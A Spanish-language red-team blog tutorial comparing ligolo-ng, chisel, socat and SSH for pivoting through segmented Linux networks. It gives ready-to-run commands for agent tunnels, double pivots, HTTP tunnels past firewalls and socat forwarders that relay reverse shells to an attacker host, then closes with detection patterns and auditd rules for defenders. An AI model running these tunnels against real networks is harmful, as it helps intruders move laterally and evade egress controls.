---
title: "Pivoting y Túneles Avanzados en Linux: ligolo-ng, chisel y socat frente a SSH"
categories: [Ciberseguridad, Red Team]
tags: [Linux, Red Team, Pivoting, Tuneles, Ligolo, Chisel, OpSec]
date: 2027-01-09
published: true
page_id: 46
---

{% assign _030_movimiento_lateral = site.posts | where: "page_id", 30 | first %}
{% assign _031_evasion_deteccion_opsec = site.posts | where: "page_id", 31 | first %}
{% assign _036_nmap_avanzado = site.posts | where: "page_id", 36 | first %}

En <a href="{{ _030_movimiento_lateral.url }}">Movimiento Lateral y Pivoting en Redes Linux</a> cubrimos los fundamentos con SSH (`-L`, `-R`, `-D`). Sin embargo, en entornos reales suele llegar el momento en que **`ssh -D` se queda corto**: necesitas escanear subredes enteras con Nmap sin la lentitud de `proxychains`, recibir una *reverse shell* desde una red que no enruta hacia tu máquina, atravesar un *firewall* que solo permite HTTP/HTTPS saliente, o montar un salto puntual en un servidor mínimo donde no tienes credenciales SSH.

En este manual de campo comparamos de forma operativa **`ligolo-ng`**, **`chisel`**, **`socat`** y **SSH**, incluyendo **doble pivoting**, **listeners inversos**, cuándo elegir cada uno y qué huella dejan en red y procesos.

> **Aviso de laboratorio:** Todas las pruebas y técnicas de este artículo deben ejecutarse únicamente en entornos propios, laboratorios controlados o sistemas con autorización explícita por escrito.

### 📋 Ficha Técnica

| Atributo | Detalle |
| :--- | :--- |
| **Entorno** | Redes internas segmentadas y multi-homing (GNU/Linux) |
| **Herramientas** | `ligolo-ng`, `chisel`, `socat`, `ssh`, `ip route`, `auditd` |
| **Enfoque** | Enrutamiento L3 (`TUN`), *listeners* inversos, doble pivoting, túneles HTTP/TLS, *port forwarding* y detección |
| **Relación** | Complementa Movimiento Lateral (`#030`), OpSec (`#031`) y Nmap Avanzado (`#036`) |

## Índice

* [1. Por qué `ssh -D` + `proxychains` se queda corto](#limite-ssh)
* [2. `ligolo-ng`: enrutamiento nativo de subredes (sin `proxychains`)](#ligolo-ng)
* [3. *Listeners* inversos y doble pivoting con `ligolo-ng`](#doble-pivot)
* [4. `chisel`: túneles inversos sobre HTTP/WebSockets](#chisel)
* [5. `socat`: *port forwarding* rápido y redirección puntual](#socat)
* [6. Detección en red (`auditd` / NetFlow / Zeek) y *hardening*](#deteccion-hardening)
* [7. Matriz de decisión rápida](#matriz-decision)

<br>

---

<div id="limite-ssh"></div>

## 1. Por qué `ssh -D` + `proxychains` se queda corto

El proxy SOCKS5 con `ssh -D 1080` funciona muy bien para tráfico HTTP/TCP puntual, pero presenta tres limitaciones claras en una evaluación interna:

* **No enruta ICMP ni UDP de forma nativa:** limita `ping`, `snmpwalk`, consultas DNS y ciertos escaneos de <a href="{{ _036_nmap_avanzado.url }}">Nmap Avanzado</a>.
* **Penalización de rendimiento:** obliga a usar `proxychains` con `-sT` (TCP connect) y rompe herramientas que abren múltiples conexiones o usan *raw sockets*.
* **Requiere acceso SSH o cuenta interactiva:** si tu *foothold* es una ejecución de comandos vía web (RCE) o un contenedor mínimo sin `sshd`, necesitarás otra herramienta.

<br>

---

<div id="ligolo-ng"></div>

## 2. `ligolo-ng`: enrutamiento nativo de subredes (sin `proxychains`)

**`ligolo-ng`** crea una interfaz virtual **`TUN`** en tu máquina atacante y transporta el tráfico TCP/UDP/ICMP a través de un agente ligero ejecutado en el host pivote. El agente no requiere `root` para sus operaciones básicas, pero la máquina atacante sí necesita crear y administrar la interfaz TUN y las rutas.

```bash
# En tu máquina atacante: crear la interfaz TUN y levantar el proxy
❯ sudo ip tuntap add user $USER mode tun ligolo
❯ sudo ip link set ligolo up
❯ ./proxy -selfcert -laddr 0.0.0.0:11601

# En el host pivote (sin requerir root): conectar hacia tu proxy
❯ ./agent -connect 10.10.10.5:11601 -ignore-cert

# De vuelta en la consola de ligolo-ng: seleccionar sesión e iniciar el túnel
ligolo-ng » session
ligolo-ng » start

# En tu máquina atacante: añadir la ruta hacia la subred interna (ej. 172.16.10.0/24)
❯ sudo ip route add 172.16.10.0/24 dev ligolo
```

A partir de ese momento puedes usar `nmap`, `curl`, `smbclient`, `redis-cli` o `ssh` **directamente contra `172.16.10.x`**, sin `proxychains` y con velocidad nativa.

> **Tip operativo:** Puedes inspeccionar las interfaces y subredes alcanzables desde el pivote directamente dentro de la consola de `ligolo-ng` usando el comando `ifconfig`, evitando ejecutar comandos extra en la shell remota.

<br>

---

<div id="doble-pivot"></div>

## 3. *Listeners* inversos y doble pivoting con `ligolo-ng`

Uno de los problemas clásicos en redes segmentadas es **recibir una *reverse shell* o descargar un archivo desde un host interno (`172.16.10.15`) que no tiene ruta hacia tu máquina atacante (`10.10.10.5`)**. En `ligolo-ng`, esto se resuelve con `listener_add`:

```bash
# Dentro de la sesión activa en ligolo-ng:
# Todo lo que llegue al puerto 4444 del pivote se reenviará a tu puerto 9001 local
ligolo-ng » listener_add --addr 0.0.0.0:4444 --to 127.0.0.1:9001 --tcp

# Comprobar los listeners activos
ligolo-ng » listener_list
```

### Cómo encadenar un doble pivot (tercera red `192.168.50.0/24`)

Si comprometes `172.16.10.15` y descubres que tiene acceso a una tercera red aislada (`192.168.50.0/24`):

1. **Crea un *listener* en el primer pivote** que reenvíe el puerto del agente hacia tu proxy local:
   ```bash
   ligolo-ng » listener_add --addr 0.0.0.0:11601 --to 127.0.0.1:11601 --tcp
   ```
2. **Sube y ejecuta `./agent` en el segundo pivote (`172.16.10.15`)** apuntando a la IP interna del primer pivote (`172.16.10.1:11601`).
3. **Crea una segunda interfaz `TUN` (`ligolo2`)** en tu atacante, selecciona la nueva sesión, inicia el túnel (`start`) y añade la ruta:
   ```bash
   ❯ sudo ip tuntap add user $USER mode tun ligolo2
   ❯ sudo ip link set ligolo2 up
   ❯ sudo ip route add 192.168.50.0/24 dev ligolo2
   ```

<br>

---

<div id="chisel"></div>

## 4. `chisel`: túneles inversos sobre HTTP/WebSockets

Cuando el *firewall* saliente inspecciona protocolos o solo permite tráfico web (`80`/`443`), **`chisel`** encapsula túneles TCP/SOCKS dentro de conexiones HTTP/WebSockets. El cifrado depende de cómo se configure el transporte: puede usar HTTPS/TLS o, si se configura un transporte HTTP sin TLS, el tráfico no estará cifrado end-to-end.

```bash
# En tu máquina atacante: levantar el servidor en modo reverse con autenticación
❯ ./chisel server -p 8443 --reverse --auth operador:ClaveFuerte2027

# En el host pivote: abrir un proxy SOCKS5 inverso hacia el atacante
❯ ./chisel client --auth operador:ClaveFuerte2027 10.10.10.5:8443 R:socks

# Alternativa: reenvío puntual de un único puerto interno (sin levantar SOCKS)
❯ ./chisel client --auth operador:ClaveFuerte2027 10.10.10.5:8443 R:8080:172.16.10.15:80
```

La bandera `--auth` evita que terceros en la red puedan acoplarse accidentalmente al servidor `chisel` expuesto en tu laboratorio o auditoría.

<br>

---

<div id="socat"></div>

## 5. `socat`: *port forwarding* rápido y redirección puntual

Si **`socat`** ya está instalado en el servidor pivote (evitando subir binarios nuevos y reduciendo huella en disco), resuelve un salto directo en una sola línea:

```bash
# Reenviar todo lo que entre al puerto 8080 del pivote hacia un servicio interno
❯ socat TCP-LISTEN:8080,fork,reuseaddr TCP:172.16.10.15:80

# Ejemplo inverso: redirigir una reverse shell de un host aislado hacia el atacante
❯ socat TCP-LISTEN:4444,fork,reuseaddr TCP:10.10.10.5:9001
```

La opción `reuseaddr` evita errores de *address already in use* al reiniciar el comando, y `fork` permite atender múltiples conexiones simultáneas sin cerrar el túnel tras la primera petición.

<br>

---

<div id="deteccion-hardening"></div>

## 6. Detección en red (`auditd` / NetFlow / Zeek) y *hardening*

Como repasamos en <a href="{{ _031_evasion_deteccion_opsec.url }}">Evasión de Detección y OpSec en Linux</a>, los túneles pueden dejar patrones observables tanto en el host como en la red:

* **Conexiones persistentes salientes de larga duración:** especialmente desde servidores que normalmente no inician sesiones externas o hacia puertos no estándar (`11601`, `8443`).
* **Tráfico *east-west* anómalo:** un único host pivote abriendo conexiones TCP/UDP hacia decenas de IPs internas distintas en pocos segundos (patrón típico de escaneo enrutado).
* **Binarios nuevos en rutas temporales:** ejecución directa de `agent` o `chisel` desde `/tmp`, `/dev/shm` o `/var/tmp`.

### Reglas `auditd` de alta fidelidad

```bash
# Detectar ejecuciones desde directorios temporales (donde suelen subirse agentes)
-a always,exit -F arch=b64 -S execve -F dir=/tmp -k exec_from_tmp
-a always,exit -F arch=b64 -S execve -F dir=/dev/shm -k exec_from_shm

# Tambien podría ser con:
-w /tmp/ -p x -k exec_from_tmp
-w /dev/shm/ -p x -k exec_from_shm
```

**Contramedidas clave:** segmentación estricta de red entre VLANs, *egress filtering* por host (solo puertos/destinos estrictamente necesarios), monitoreo de flujos internos (NetFlow / Zeek) y alertas sobre creación inesperada de *sockets* en escucha (`ss -tulpn`).

<br>

---

<div id="matriz-decision"></div>

## 7. Matriz de decisión rápida

| Herramienta | Mejor escenario | Requiere `root` en pivote | Velocidad / Comodidad |
| :--- | :--- | :--- | :--- |
| **`ssh -D` / `-L` / `-R`** | Acceso rápido cuando ya tienes credenciales SSH | No | Media (requiere `proxychains` para SOCKS) |
| **`ligolo-ng`** | Escanear subredes completas, doble pivot y *listeners* inversos | No | **Alta** (enrutamiento nativo vía `TUN`) |
| **`chisel`** | Atravesar firewalls estrictos vía HTTP/WebSockets | No | Media–Alta |
| **`socat`** | *Port forwarding* puntual usando utilidades nativas | No | Alta (para un puerto único) |

# Cierre

Dominar la diferencia entre un proxy SOCKS puntual y una interfaz **`TUN`** enrutada —junto con `listener_add` para *reverse shells* y doble pivoting— marca un salto enorme en estabilidad y precisión cuando operas dentro de redes internas segmentadas.
